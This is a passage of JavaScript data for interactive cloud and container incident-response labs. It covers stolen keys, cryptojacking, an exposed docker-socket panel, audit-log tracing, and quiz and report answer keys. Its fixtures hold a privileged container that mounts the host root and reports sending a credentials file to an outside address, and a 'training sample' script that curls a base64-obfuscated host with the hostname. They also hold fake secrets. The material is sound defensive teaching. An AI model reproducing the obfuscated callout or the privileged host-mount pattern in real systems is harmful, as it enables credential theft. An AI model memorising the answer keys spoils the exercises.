storage:PutObject, without a star."},{k:"if",cond:"cannot(deploy, storage:PutObject, srn:skerry:storage:::harbourline-backup/x.tar.gz)",html:"Now the backup would fail. The resource has to be <code>srn:skerry:storage:::harbourline-backup/*</code>, with <code>/*</code> at the end."}],hints:["Console: Identity, Policies, <code>deploy-all</code>. You can edit the document there.","One statement: Allow, <code>storage:PutObject</code>, <code>srn:skerry:storage:::harbourline-backup/*</code>. In the terminal, use <code>update-policy</code>.","The answer below writes the document into a file, and uses it."],learnHtml:"The script only writes backups. With a small policy, the whole night would have been harmless. This is the real repair. The rest was cleaning up.",answer:{cmds:[`echo '{"Version": "2024-05-01", "Statement": [{"Sid": "WriteBackups", "Effect": "Allow", "Action": "storage:PutObject", "Resource": "srn:skerry:storage:::harbourline-backup/*"}]}' > ~/deploy.json`,"skerry identity update-policy --policy-name deploy-all --policy-document file:///home/learner/deploy.json"]},titleHtml:"The policy <code>deploy-all</code> allows everything. Change its document: only <code>storage:PutObject</code>, and only into <code>harbourline-backup</code>"},{id:"rest",title:"Clear the rest of the list: no finding may be CRITICAL or HIGH any more",type:"simulated_state",condition:"findings(CRITICAL, 0) && findings(HIGH, 0) && mfa(martin) && mfa(root)",see:{t:"The usual mistakes",id:"s-the-usual-mistakes"},near:[{k:"if",cond:"mfa(root) && !mfa(martin)",html:"Root is safe. Now martin."},{k:"if",cond:"mfa(root) && mfa(martin) && !findings(HIGH, 0)",html:"Nearly. Look at the Advisor again: which finding is still HIGH?"}],hints:["Three things are left: the second factor for root and for martin, and an old key that nobody has used for 310 days.","<code>enable-mfa-device</code> for both. For the key of <code>old-scanner</code>: <code>update-access-key</code> with Inactive.","The three commands are in the answer below."],learnHtml:"Go back to the Advisor, and work through the list. Each finding tells you what to do. MEDIUM and LOW can wait until tomorrow.",answer:{cmds:["skerry identity enable-mfa-device --user-name root","skerry identity enable-mfa-device --user-name martin","skerry identity update-access-key --user-name old-scanner --access-key-id SKAK0LDSC4NN3RB7WQ2E --status Inactive",'skerry advisor list-findings --query "Findings[].[Severity,Title]" --output table']},titleHtml:"Clear the rest of the list: no finding may be CRITICAL or HIGH any more"},{id:"budget",title:"Next time, Mary wants to know it on the same day. Create a budget of 100 euros a month",type:"simulated_state",condition:"budget(100)",see:{t:"Alarms",id:"s-alarms"},near:[],hints:["Console: Billing, Budgets, Create budget.","Terminal: <code>skerry billing create-budget</code>, with a name and <code>--limit</code>.","<code>skerry billing create-budget --budget-name monthly --limit 100 --alarm-at 80 --email ops@harbourline.lab</code>"],learnHtml:"The thieves came in the evening, and Mary saw it by luck in the morning. With a budget, a message would have come in the night. The normal month costs less than 60 euros, so 100 is a good limit. This month, it will ring at once.",answer:{cmds:["skerry billing create-budget --budget-name monthly --limit 100 --alarm-at 80 --email ops@harbourline.lab"]},titleHtml:"Next time, Mary wants to know it on the same day. Create a budget of 100 euros a month"}],flags:[],quiz:[{id:"q1",prompt:"A key was on a public page for ten minutes, and you have deleted the page. What now?",options:["Nothing, ten minutes are too short for a thief","Change the name of the user that has the key","Switch the key off, and read the audit log","Wait, and watch the bill for some days"],correct:2,explanation:"Machines read new public code all the time. Treat a key that has been public for one minute as stolen.",promptHtml:"A key was on a public page for ten minutes, and you have deleted the page. What now?",optionsHtml:["Nothing, ten minutes are too short for a thief","Change the name of the user that has the key","Switch the key off, and read the audit log","Wait, and watch the bill for some days"],explHtml:"Machines read new public code all the time. Treat a key that has been public for one minute as stolen."},{id:"q2",prompt:"Why do you look for new users and keys before you relax?",options:["Old keys stop working when there are new ones","Intruders often leave a second way in for later","The provider needs the list for its statistics","New users cost money for every month that they exist"],correct:1,explanation:"This is called persistence. New users, keys, roles, SSH keys and changed policies are the usual places.",promptHtml:"Why do you look for new users and keys before you relax?",optionsHtml:["Old keys stop working when there are new ones","Intruders often leave a second way in for later","The provider needs the list for its statistics","New users cost money for every month that they exist"],explHtml:"This is called persistence. New users, keys, roles, SSH keys and changed policies are the usual places."},{id:"q3",prompt:"What does a budget do when the limit is reached?",options:["It gives a discount","It stops all servers","It closes the account","It sends a message"],correct:3,explanation:"A budget is an alarm, not a brake. Somebody has to read the message and act.",promptHtml:"What does a budget do when the limit is reached?",optionsHtml:["It gives a discount","It stops all servers","It closes the account","It sends a message"],explHtml:"A budget is an alarm, not a brake. Somebody has to read the message and act."},{id:"q4",prompt:"Why do strangers start servers with graphics cards in your account?",options:["To hide the data that they have taken","To test whether your alarms work at night","To mine cryptocurrency, and you pay the bill","To play games without buying a computer"],correct:2,explanation:"This is cryptojacking. Usually in a region that you do not use, because you do not look there.",promptHtml:"Why do strangers start servers with graphics cards in your account?",optionsHtml:["To hide the data that they have taken","To test whether your alarms work at night","To mine cryptocurrency, and you pay the bill","To play games without buying a computer"],explHtml:"This is cryptojacking. Usually in a region that you do not use, because you do not look there."},{id:"q5",prompt:"Who is responsible when a customer leaves a bucket open for the whole world?",options:["The provider","The customer","The browser","Nobody"],correct:1,explanation:"Settings and rights are always the customer's part of the shared responsibility.",promptHtml:"Who is responsible when a customer leaves a bucket open for the whole world?",optionsHtml:["The provider","The customer","The browser","Nobody"],explHtml:"Settings and rights are always the customer&#39;s part of the shared responsibility."}],groups:[{title:"What is going on?",checks:["count","region","who"]},{title:"Throw them out",checks:["key","door","out","miners","trail","data"]},{title:"Close what was open",checks:["bucket","ports","small","rest","budget"]}],walk:`<ol>
<li>Advisor: 3 findings are CRITICAL</li>
<li>Billing, by region: south-1</li>
<li>Audit log, RunInstances: deploy</li>
<li><code>skerry identity update-access-key --user-name deploy --access-key-id SKAKD3PL0Y7N2QX84JTM --status Inactive</code></li>
<li>Audit log, CreateUser: svc-monitor</li>
<li>Delete its key, detach its policy, delete the user</li>
<li>Terminate node-1, node-2 and node-3 in south-1</li>
<li><code>skerry audit start-logging --name harbourline-trail</code></li>
<li>Audit log, GetObject: customers-2026.csv</li>
<li>All four settings of Block public access</li>
<li><code>db-sg</code>: 5432 from <code>web-sg</code>. <code>web-sg</code>: 22 from 203.0.113.20/32</li>
<li>New document for <code>deploy-all</code></li>
<li>MFA for root and martin, the key of old-scanner off</li>
<li>Budget of 100 euros</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>The mistakes that open most cloud accounts, and how to find them</li>
<li>How to read the trace of a stolen key in the audit log</li>
<li>What to do first, and what later, when somebody is in your account</li>
<li>How to notice it on the same day next time</li>
</ul>
<p>You work as the administrator of Harbourline here, on its own account. Everything that you see of the intruder is a story in a simulation.</p>
<h2 id="s-the-usual-mistakes">The usual mistakes</h2>
<p>Clouds are rarely broken with clever tricks. Somebody has left a door open, or a key in the lock. This is the list to check in every account:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Mistake</th>
<th>How to find it</th>
<th>How to repair it</th>
</tr>
</thead>
<tbody><tr>
<td>Access key in code, an image, a chat</td>
<td>Audit log, scanners for secrets</td>
<td>Switch off, make new, clean up</td>
</tr>
<tr>
<td>Old keys that nobody uses</td>
<td>Credential report</td>
<td>Switch off, delete later</td>
</tr>
<tr>
<td>No second factor (<strong>MFA</strong>)</td>
<td>Credential report</td>
<td>Turn it on, first for root</td>
</tr>
<tr>
<td>Too many rights, <code>&quot;Action&quot;: &quot;*&quot;</code></td>
<td>Read the policies</td>
<td>Name actions and resources</td>
</tr>
<tr>
<td>Bucket open for the world</td>
<td>Storage, column Access</td>
<td>Block public access</td>
</tr>
<tr>
<td>Database or SSH open for <code>0.0.0.0/0</code></td>
<td>Security groups, network map</td>
<td>Only the addresses or groups that need it</td>
</tr>
<tr>
<td>Metadata without a token</td>
<td>Details of a server</td>
<td>Token required</td>
</tr>
<tr>
<td>Disk without encryption</td>
<td>Volumes</td>
<td>Encrypt</td>
</tr>
<tr>
<td>Nobody records, nobody reads</td>
<td>Audit log, Trail</td>
<td>Record all regions, keep it in a separate place</td>
</tr>
<tr>
<td>No budget, forgotten servers</td>
<td>Billing</td>
<td>Budget with an alarm, look at all regions</td>
</tr>
</tbody></table></div>
<p>Providers have a tool that searches for most of this. At Skerry, it is called <strong>Advisor</strong>. It only knows settings. It cannot know whether a user <em>should</em> exist. That is your part.</p>
<h2 id="s-a-key-has-been-stolen">A key has been stolen</h2>
<p>Machines read every new public page with code, all day, and look for the letters with which keys begin. From the moment when a key appears until the first try, it often takes only minutes. <strong>Deleting the page does not help.</strong> Only one thing helps: make the key useless.</p>
<p>What a thief usually does, in this order:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Step</th>
<th>Trace in the audit log</th>
</tr>
</thead>
<tbody><tr>
<td>Who am I?</td>
<td><code>GetCallerIdentity</code></td>
</tr>
<tr>
<td>What is here?</td>
<td><code>ListUsers</code>, <code>ListBuckets</code>, <code>DescribeInstances</code></td>
</tr>
<tr>
<td>Take data</td>
<td><code>GetObject</code></td>
</tr>
<tr>
<td>Hide</td>
<td><code>StopLogging</code>, <code>DeleteTrail</code></td>
</tr>
<tr>
<td>Keep a second way in (<strong>persistence</strong>)</td>
<td><code>CreateUser</code>, <code>CreateAccessKey</code>, <code>AttachUserPolicy</code></td>
</tr>
<tr>
<td>Make money</td>
<td><code>RunInstances</code>, many, large, in a strange region</td>
</tr>
</tbody></table></div>
<p>The last step is called <strong>cryptojacking</strong>: they calculate cryptocurrency, and you pay the bill. Signs in the log are a new source address, a new program (<code>UserAgent</code>), an unusual time, an unusual region, and errors such as <code>InstanceLimitExceeded</code>.</p>
<pre><code>skerry audit lookup-events --lookup-attributes AttributeKey=Username,AttributeValue=deploy
skerry audit lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=CreateUser
</code></pre>
<h2 id="s-the-right-order">The right order</h2>
<ol>
<li><strong>Contain.</strong> Switch the stolen key off. <code>Inactive</code> is enough, and keeps the traces. Do not delete yet</li>
<li><strong>Look for more doors.</strong> New users, new keys, changed policies, new roles, foreign SSH keys</li>
<li><strong>Stop the damage.</strong> Close the doors, terminate foreign servers in <strong>all</strong> regions. In a real case, first take a snapshot of one disk for the investigation</li>
<li><strong>Find out what is gone.</strong> Which data, how much, when? If it is about people, there are laws with short deadlines. In the EU, the authority has to be informed within 72 hours</li>
<li><strong>Repair the cause.</strong> Not only the key, but also why it was in a script, and why it could do so much</li>
<li><strong>Learn.</strong> Alarms, budget, fewer rights. Write down what happened</li>
</ol>
<p>Providers often help with the bill, if you react quickly and tell them. Ask their support.</p>
<h2 id="s-keys-and-rights">Keys and rights</h2>
<p>A key in a file can be copied, so it should hurt as little as possible:</p>
<ul>
<li>Use <strong>roles</strong> for servers. Then there is no key to lose</li>
<li>If you need a key: one program, one key, one small policy</li>
<li>The backup script only has to <strong>write</strong> new files. It does not have to read, to delete, or to start servers</li>
</ul>
<pre><code>{ &quot;Effect&quot;: &quot;Allow&quot;, &quot;Action&quot;: &quot;storage:PutObject&quot;, &quot;Resource&quot;: &quot;srn:skerry:storage:::harbourline-backup/*&quot; }
</code></pre>
<p>With this policy, the thief of our story could have written a file into a bucket. And that would have been all.</p>
<h2 id="s-alarms">Alarms</h2>
<ul>
<li>A <strong>budget</strong> sends a message, when the month becomes more expensive than planned. It is an alarm, not a brake: nothing is switched off</li>
<li>An alarm for <code>StopLogging</code>, for a login of root, and for new access keys is worth more than a hundred reports</li>
<li>Keep the audit log in a bucket of another account. So nobody who gets into this one can delete it</li>
</ul>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/61/r3/final" target="_blank" rel="noopener noreferrer">NIST SP 800-61 Rev. 3, Incident Response</a></li>
<li><a href="https://attack.mitre.org/matrices/enterprise/cloud/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK, Cloud Matrix</a></li>
<li><a href="https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">OWASP Secrets Management Cheat Sheet</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"oneminute",title:"Sixty seconds",story:"Researchers put a cloud key on a public code page on purpose, as bait. It took one minute until somebody used it. Machines watch the stream of new code all day. The good side does it as well: some code hosts warn you, or tell the provider, before you have closed the browser.",clue:"How would a machine search? Use `grep` for the first letters of a key, `SKAK`, in your home folder.",when:"tried(/grep .*SKAK/)",link:["Credentials abused within 1 minute","https://www.comparitech.com/blog/information-security/github-honeypot/"],clueHtml:"How would a machine search? Use <code>grep</code> for the first letters of a key, <code>SKAK</code>, in your home folder."},{id:"codespaces",title:"The company that was deleted",story:"In June 2014, somebody got into the cloud console of Code Spaces, a code hosting company, and wanted money. When the owners changed the password, he used the extra logins that he had made, and deleted servers, data and backups. All of it was in one account. After twelve hours, the company was finished.",clue:"Look up how to delete the most: read the help of `terminate-instances`.",when:"tried(/terminate-instances +(help|--help)/)",link:["Murder in the Amazon cloud","https://www.infoworld.com/article/2179073/murder-in-the-amazon-cloud.html"],clueHtml:"Look up how to delete the most: read the help of <code>terminate-instances</code>."},{id:"loop72",title:"A very expensive test",story:"In 2020, a small company tested a new program in the cloud, with a budget of 7 dollars and a free plan. The program opened web pages, and each page started more copies of it. Some hours later, the bill was 72,000 dollars. The provider let them off, and they wrote an honest report.",clue:"How bad is it? Ask the billing service for its forecast.",when:"tried(/get-cost-forecast/)",link:["Google Cloud over Run, The Register","https://www.theregister.com/off-prem/2020/12/10/google-cloud-overrun-how-a-free-trial-experiment-ended-with-a-72000-bill-overnight/399601"],clueHtml:"How bad is it? Ask the billing service for its forecast."}]},{schema_version:1,id:"16-case-file",title:"Case file: the open door",summary:"A strange container, a stolen key, and manifests that anybody can read. Follow one intruder through containers, a virtual machine and the cloud, and close every door.",track:"core",difficulty:"advanced",estimated_minutes:75,tags:["incident-response","containers","virtual-machines","cloud","evidence"],objectives:["Find a container that does not belong there","Save evidence before you clean up","Follow a stolen key into the cloud","Look at a strange program in an isolated machine","Repair the cause, and write a short report"],standards:{nist:["SP 800-61","SP 800-190"],mitre_attack:["T1610","T1611","T1552.001","T1078.004","T1530"],cis:["Control 8","Control 17"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["containers","vmm","cloud"],world:{admin:!0},apps:["terminal","console","slipway","boxview","report","guide"],open:["terminal"],banner:!1,notify:{title:"Case 0718",body:"From Paige: somebody has opened our manifests for the whole world, and our cloud account shows a strange address. Lily says that files01 has been slow since last night. You have written permission for files01, the lab machine and the cloud account. Find out what happened, stop it, and write the report.",icon:"report"},files:[{path:"/home/learner/board/compose.yaml",content:`# The berth board
services:
  web:
    image: nginx:1.27-alpine
    ports:
      - "8080:80"
    restart: unless-stopped
  api:
    image: registry.harbourline.lab/berth-api:1.5
    restart: unless-stopped
  # Martin: a page to click containers. Only for a test!
  panel:
    image: registry.harbourline.lab/panel:0.9
    ports:
      - "9000:9000"
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
      - ./panel.log:/var/lib/panel/access.log
`},{path:"/home/learner/board/panel.log",content:`2026-11-17 08:00:02 panel 0.9 listening on 0.0.0.0:9000, no password set
2026-11-17 08:03:40 GET /containers from 10.20.4.66 200
2026-11-17 21:58:19 GET /containers from 198.51.100.201 200
2026-11-17 21:59:02 POST /containers/create from 198.51.100.201 201 name=sys-cache privileged=true
2026-11-17 21:59:03 POST /containers/sys-cache/start from 198.51.100.201 204
2026-11-17 22:20:47 GET /containers from 198.51.100.201 200
`},{path:"/home/ops/.skerry/credentials",owner:"ops",mode:"600",content:`[default]
access_key_id = SKAK5YNC0PS7MANIF3ST
secret_access_key = h2NfVw9RzLq4TsYb6KcGx8PmDj3EaUu7QiXo1BvC
`}],docker:{images:["nginx:1.27-alpine","alpine:3.20","registry.harbourline.lab/berth-api:1.5"],run:["docker compose -f /home/learner/board/compose.yaml up -d",`docker run -d --name sys-cache --privileged --restart always -v /:/host alpine:3.20 sh -c "echo -e '22:00:11 reading /host/etc/hostname: files01\\n22:00:12 reading /host/home/ops/.ssh: no keys\\n22:00:14 found /host/home/ops/.skerry/credentials\\n22:00:15 sent 1 file to 198.51.100.201'; sleep 999999"`],ago:1},vmm:{machines:[{name:"labbox",os:"ubuntu",cpu:2,mem:2048,disk:20,mode:"nat",state:"running",note:"For looking at strange files",files:[{path:"/home/learner/sample/tide-fix.sh",mode:"755",age:.1,content:`#!/bin/bash
# Training sample for Shell School. It asks for a page, and does nothing else.
echo "tide-fix 2.1, checking the tides ..."
H=$(echo OTkuMzExLjAuMzAy | base64 -d | rev)
curl -s -m 2 "http://$H/tides?from=$(hostname)" || echo "no connection to $H"
`},{path:"/home/learner/sample/where-from.txt",age:.1,content:`Lily found this in the folder /tmp of files01 this morning.
`}]}]},cloud:{users:[{name:"learner",policies:["AdministratorAccess"],mfa:!0,console:!0,last:0,keys:[{age:12,used:1}]},{name:"ops",policies:["AdministratorAccess"],mfa:!0,console:!0,last:2},{name:"martin",policies:["ComputeFullAccess"],mfa:!0,console:!0,last:1},{name:"sync",policies:["sync-manifests"],keys:[{id:"SKAK5YNC0PS7MANIF3ST",secret:"h2NfVw9RzLq4TsYb6KcGx8PmDj3EaUu7QiXo1BvC",age:70,used:0}]}],policies:[{name:"sync-manifests",desc:"Copies the manifests, and a bit more",age:70,doc:{Version:"2024-05-01",Statement:[{Effect:"Allow",Action:["storage:*","network:*"],Resource:"*"}]}}],sgs:[{name:"web-sg",desc:"Tide page",in:["22 203.0.113.20/32","80 0.0.0.0/0","22 198.51.100.201/32"]}],instances:[{name:"tide-web",type:"s1.small",sgs:["web-sg"],web:`<h1>Tides</h1>
`,age:210,encrypted:!0}],buckets:[{name:"harbourline-manifests",block:!1,versioning:!0,policy:{Version:"2024-05-01",Statement:[{Effect:"Allow",Principal:"*",Action:"storage:GetObject",Resource:"srn:skerry:storage:::harbourline-manifests/*"}]},objects:[{key:"2026-11/aurora.csv",body:`ship,container,contents
Aurora,HBLU 204417,coffee
`,age:3},{key:"2026-11/skua.csv",body:`ship,container,contents
Skua,HBLU 100391,machine parts
`,age:1}]},{name:"harbourline-docs",objects:[{key:"readme.txt",body:`Documents of Harbourline
`}]},{name:"harbourline-logs",objects:[{key:"audit/2026-11-17.json.gz",size:31877,age:1}]}],budgets:[{name:"monthly",limit:100}],events:[{t:"2026-11-17 02:00:03",user:"sync",key:"SKAK5YNC0PS7MANIF3ST",service:"storage",op:"PutObject",res:"srn:skerry:storage:::harbourline-manifests/2026-11/skua.csv"},{t:"2026-11-17 09:12:40",user:"ops",service:"compute",op:"CreateTags",agent:"console.skerry.example"},{t:"2026-11-17 22:04:51",user:"sync",key:"SKAK5YNC0PS7MANIF3ST",service:"identity",op:"GetCallerIdentity",ip:"198.51.100.201"},{t:"2026-11-17 22:05:20",user:"sync",key:"SKAK5YNC0PS7MANIF3ST",service:"storage",op:"ListBuckets",ip:"198.51.100.201"},{t:"2026-11-17 22:06:02",user:"sync",key:"SKAK5YNC0PS7MANIF3ST",service:"identity",op:"CreateUser",ip:"198.51.100.201",params:{userName:"backup2"},err:"AccessDenied",msg:"User is not authorized to perform: identity:CreateUser"},{t:"2026-11-17 22:07:33",user:"sync",key:"SKAK5YNC0PS7MANIF3ST",service:"storage",op:"DeletePublicAccessBlock",ip:"198.51.100.201",params:{bucket:"harbourline-manifests"},res:"srn:skerry:storage:::harbourline-manifests"},{t:"2026-11-17 22:07:58",user:"sync",key:"SKAK5YNC0PS7MANIF3ST",service:"storage",op:"PutBucketPolicy",ip:"198.51.100.201",params:{bucket:"harbourline-manifests"},res:"srn:skerry:storage:::harbourline-manifests"},{t:"2026-11-17 22:11:15",user:"sync",key:"SKAK5YNC0PS7MANIF3ST",service:"network",op:"AuthorizeSecurityGroupIngress",ip:"198.51.100.201",params:{groupName:"web-sg",protocol:"tcp",port:"22",cidr:"198.51.100.201/32"}}]}},report:{title:"Incident report, case 0718",intro:"One page for Paige. Short, and only what you can prove.",fields:[{label:"How did the intruder get in?",options:["With a guessed password","Through the panel on port 9000","Through a hole in nginx","With an e-mail"],accept:["Through the panel on port 9000"],wrong:"Read the logs of the panel. Who created the container sys-cache?"},{label:"From which address?",placeholder:"x.x.x.x",accept:["198.51.100.201"],wrong:"It is in the logs of the panel, and in the audit log of the cloud."},{label:"Why could a container read files of files01?",options:["The whole disk was mounted in it","It guessed the password of root","Containers can always do that","The image was too old"],accept:["The whole disk was mounted in it"],wrong:"Look at the mounts of sys-cache in your notes, or in the lesson of lab 11."},{label:"Which cloud user was misused?",placeholder:"name",accept:["sync"],wrong:"Whose key was in the stolen file? The audit log has the name."},{label:"Since when were the manifests open? Time in UTC",help:"17 November, hour and minute. Look for PutBucketPolicy.",placeholder:"hh:mm",accept:["22:07","22:07:58","22:08"],wrong:"The audit log has the time of PutBucketPolicy."},{label:"What prevents it next time?",options:["A longer password for Lily","A new logo","No open panels, smaller rights","Switching the cloud off at night"],accept:["No open panels, smaller rights"],wrong:"Which three mistakes made this possible?"}],success:"Case closed. In detail: no docker socket in containers, no panel without a login, and one small policy for each key. You have followed one person through three kinds of machines, and closed every door behind them."},checks:[{id:"strange",title:"Start on files01. The project in `~/board` describes three containers, but more are running. Which one does not belong there?",type:"answer_submitted",prompt:"Name",accept:["sys-cache"],see:{t:"Where to look",id:"s-where-to-look"},near:[{k:"ans",v:"panel",html:"This one is in the compose file. Keep it in mind, though."},{k:"ans",v:"board-panel-1",html:"This one is in the compose file. Keep it in mind, though."}],hints:["<code>cat ~/board/compose.yaml</code> shows the plan, <code>docker ps</code> shows the truth.","The containers of the project all begin with <code>board-</code>.","<strong>sys-cache</strong> is not in the file."],learnHtml:"Begin with what you know: the compose file is the plan. Whatever runs and is not in the plan needs an explanation. The name sounds harmless, and that is on purpose.",answer:{v:"sys-cache"},titleHtml:"Start on files01. The project in <code>~/board</code> describes three containers, but more are running. Which one does not belong there?"},{id:"mount",title:"What makes this container so dangerous? Which folder of files01 is mounted in it?",type:"answer_submitted",prompt:"Folder",accept:["/","/:/host","the whole disk","root","/ (the whole disk)"],see:{t:"Where to look",id:"s-where-to-look"},near:[{k:"ans",v:"/host",html:"That is the place inside the container. Which folder of files01 is behind it?"}],hints:["<code>docker inspect sys-cache</code> shows everything. Look at Mounts.","<code>docker inspect -f &#39;{{range .Mounts}}{{.Source}} {{.Destination}}{{end}}&#39; sys-cache</code>","The source is <strong>/</strong>, the whole disk of files01. In the container, it is under <code>/host</code>."],learnHtml:"Ask the container how it was started. You know the dangerous options from lab 11: privileged, the docker socket, and folders of the host.",answer:{v:"/"},titleHtml:"What makes this container so dangerous? Which folder of files01 is mounted in it?"},{id:"loot",title:"Its logs tell what it did last night. Which file of files01 did it send away?",detail:"Give the path as it is on files01.",type:"answer_submitted",prompt:"Full path",accept:["/home/ops/.skerry/credentials","/host/home/ops/.skerry/credentials"],see:{t:"Where to look",id:"s-where-to-look"},near:[{k:"ans",v:"/etc/hostname",html:"It has only read this one, to know where it is. What was sent?"}],hints:["<code>docker logs</code> and the name of the container.","The last lines say what was found and sent. <code>/host</code> is the disk of files01.","It sent <strong>/home/ops/.skerry/credentials</strong>, a key for the cloud that lies in the home folder of ops."],learnHtml:"Programs write logs, also the ones of intruders. This container has printed each of its steps.",answer:{v:"/home/ops/.skerry/credentials"},titleHtml:"Its logs tell what it did last night. Which file of files01 did it send away?",detailHtml:"Give the path as it is on files01."},{id:"save",title:"Evidence first. Save the logs of `sys-cache` and its full description from `docker inspect` in `~/evidence/`",type:"simulated_state",condition:'savedLike(/home/learner/evidence, /sent 1 file/) && savedLike(/home/learner/evidence, /"Privileged": true/)',see:{t:"Evidence first",id:"s-evidence-first"},near:[{k:"if",cond:'savedLike(/home/learner/evidence, /sent 1 file/) && !savedLike(/home/learner/evidence, /"Privileged"',html:"true/): The logs are safe. Now the description: <code>docker inspect sys-cache &gt; ~/evidence/sys-cache.json</code>"},{k:"if",cond:'savedLike(/home/learner/evidence, /"Privileged"',html:"true/) &amp;&amp; !savedLike(/home/learner/evidence, /sent 1 file/): The description is safe. Now the logs, with <code>docker logs</code>."},{k:"if",cond:"nobox(sys-cache) && !savedLike(/home/learner/evidence, /sent 1 file/)",html:"The container is gone, and its logs went with it. In a real case, that evidence would be lost. Here, Reset at the top right brings it back. Save first, then remove."},{k:"if",cond:"box(sys-cache) && !isdir(/home/learner/evidence)",html:"The folder does not exist yet: <code>mkdir ~/evidence</code>."}],hints:["Make the folder with <code>mkdir ~/evidence</code>. Then send the output of two commands into files with <code>&gt;</code>.","<code>docker logs sys-cache</code> and <code>docker inspect sys-cache</code>.","<code>mkdir -p ~/evidence</code>, <code>docker logs sys-cache &gt; ~/evidence/sys-cache.log 2&gt;&amp;1</code>, <code>docker inspect sys-cache &gt; ~/evidence/sys-cache.json</code>"],learnHtml:"When a container is removed, its logs and settings are gone. Two minutes for evidence now save long discussions later. Write the time and your name into your notes as well.",answer:{cmds:["mkdir -p ~/evidence","docker logs sys-cache > ~/evidence/sys-cache.log 2>&1","docker inspect sys-cache > ~/evidence/sys-cache.json"]},titleHtml:"Evidence first. Save the logs of <code>sys-cache</code> and its full description from <code>docker inspect</code> in <code>~/evidence/</code>"},{id:"stop",title:"Now remove `sys-cache`",type:"simulated_state",condition:"nobox(sys-cache)",see:{t:"Evidence first",id:"s-evidence-first"},near:[{k:"cmd",re:"docker (stop|kill)",fl:"",html:"Stopped is not gone. It could be started again, and it has the option <code>--restart always</code>. Remove it with <code>docker rm -f</code>."}],hints:["A running container is removed with force.","<code>docker rm -f</code> and the name.","<code>docker rm -f sys-cache</code>"],learnHtml:"It was started with <code>--restart always</code>. If you only stop it, it comes back when docker or files01 restarts. Remove it.",answer:{cmds:["docker rm -f sys-cache"]},titleHtml:"Now remove <code>sys-cache</code>"},{id:"key",title:"The stolen file holds a key for the cloud account. Make it useless",type:"simulated_state",condition:"keyoff(SKAK5YNC0PS7MANIF3ST)",see:{t:"The key and its trace",id:"s-the-key-and-its-trace"},near:[{k:"cmd",re:"rm .*credentials",fl:"",html:"Deleting the file does not help. The intruder has a copy. The key has to be switched off in the cloud."}],hints:["Which user has this key? <code>sudo cat /home/ops/.skerry/credentials</code> shows the id. The password for sudo is <code>shellschool</code>. In the console, look at Identity, Users.","The user is <code>sync</code>. The operation is <code>update-access-key</code> with <code>--status Inactive</code>.","<code>skerry identity update-access-key --user-name sync --access-key-id SKAK5YNC0PS7MANIF3ST --status Inactive</code>"],learnHtml:"The file is out of the house, and the key in it works from everywhere. Every minute counts now. You are administrator of the cloud account, so you can switch off any key.",answer:{cmds:["skerry identity update-access-key --user-name sync --access-key-id SKAK5YNC0PS7MANIF3ST --status Inactive"]},titleHtml:"The stolen file holds a key for the cloud account. Make it useless"},{id:"denied",title:"Read in the audit log what the intruder did with it. One attempt failed. Which operation was it?",type:"answer_submitted",prompt:"Event name",accept:["createuser","create-user","create user"],see:{t:"The key and its trace",id:"s-the-key-and-its-trace"},near:[{k:"ans",v:"putbucketpolicy",html:"This one worked, unfortunately. Look at the column with the errors."},{k:"ans",v:"accessdenied",html:"That is the error. Which operation got it?"}],hints:["Audit log in the console: search for <code>sync</code>, or for 198.51.100.201. Tick Read-only events, to see everything.","<code>skerry audit lookup-events --lookup-attributes AttributeKey=Username,AttributeValue=sync --query &quot;Events[].[EventTime,EventName,ErrorCode]&quot; --output table</code>","<strong>CreateUser</strong> ended with AccessDenied. The policy of <code>sync</code> has no rights for Identity."],learnHtml:"Follow the key through the night. It was used from the same address as the container has sent the file to. Failed attempts show what the intruder wanted, and could not get.",answer:{v:"createuser"},titleHtml:"Read in the audit log what the intruder did with it. One attempt failed. Which operation was it?"},{id:"bucket",title:"Two attempts worked. The first opened a bucket for the whole world. Close it again, with all four settings",type:"simulated_state",condition:"bucketprivate(harbourline-manifests) && bucketblock(harbourline-manifests)",see:{t:"The key and its trace",id:"s-the-key-and-its-trace"},near:[{k:"if",cond:"bucketprivate(harbourline-manifests) && !bucketblock(harbourline-manifests)",html:"Closed, but not locked. Turn on all four settings of Block public access."}],hints:["You know both locks from lab 14. Turn all four settings on again.","Then delete the policy as well. It has no purpose.","The two commands are in the answer below."],learnHtml:"DeletePublicAccessBlock, and then PutBucketPolicy: two commands, and the manifests of all ships were open for the world. This is what Paige has seen.",answer:{cmds:["skerry storage put-public-access-block --bucket harbourline-manifests --public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true","skerry storage delete-bucket-policy --bucket harbourline-manifests"]},titleHtml:"Two attempts worked. The first opened a bucket for the whole world. Close it again, with all four settings"},{id:"rule",title:"The second opened a door to a server, only for the intruder. Take this rule away",type:"simulated_state",condition:"unruled(web-sg, 22, 198.51.100.201/32) && ruled(web-sg, 22, 203.0.113.20/32) && worldopen(tide-web, 80)",see:{t:"The key and its trace",id:"s-the-key-and-its-trace"},near:[{k:"if",cond:"!ruled(web-sg, 22, 203.0.113.20/32)",html:"You have removed the rule of the office, 203.0.113.20. Add it again, and remove the one of the intruder."}],hints:["Open the event, or look at the rules of <code>web-sg</code>. Two addresses may use SSH. Which one is the office?","Remove port 22 for 198.51.100.201/32 with <code>revoke-security-group-ingress</code>.","<code>skerry network revoke-security-group-ingress --group-name web-sg --protocol tcp --port 22 --cidr 198.51.100.201/32</code>"],learnHtml:"AuthorizeSecurityGroupIngress: somebody has added a rule to the firewall of <code>tide-web</code>. It is only for one address, so it does not look dangerous in a list. That was the plan for coming back.",answer:{cmds:["skerry network revoke-security-group-ingress --group-name web-sg --protocol tcp --port 22 --cidr 198.51.100.201/32"]},titleHtml:"The second opened a door to a server, only for the intruder. Take this rule away"},{id:"small",title:"The key belongs to the user `sync`, who only copies manifests. Change the policy `sync-manifests`, so that it allows only `storage:PutObject` into `harbourline-manifests`",type:"simulated_state",condition:"can(sync, storage:PutObject, 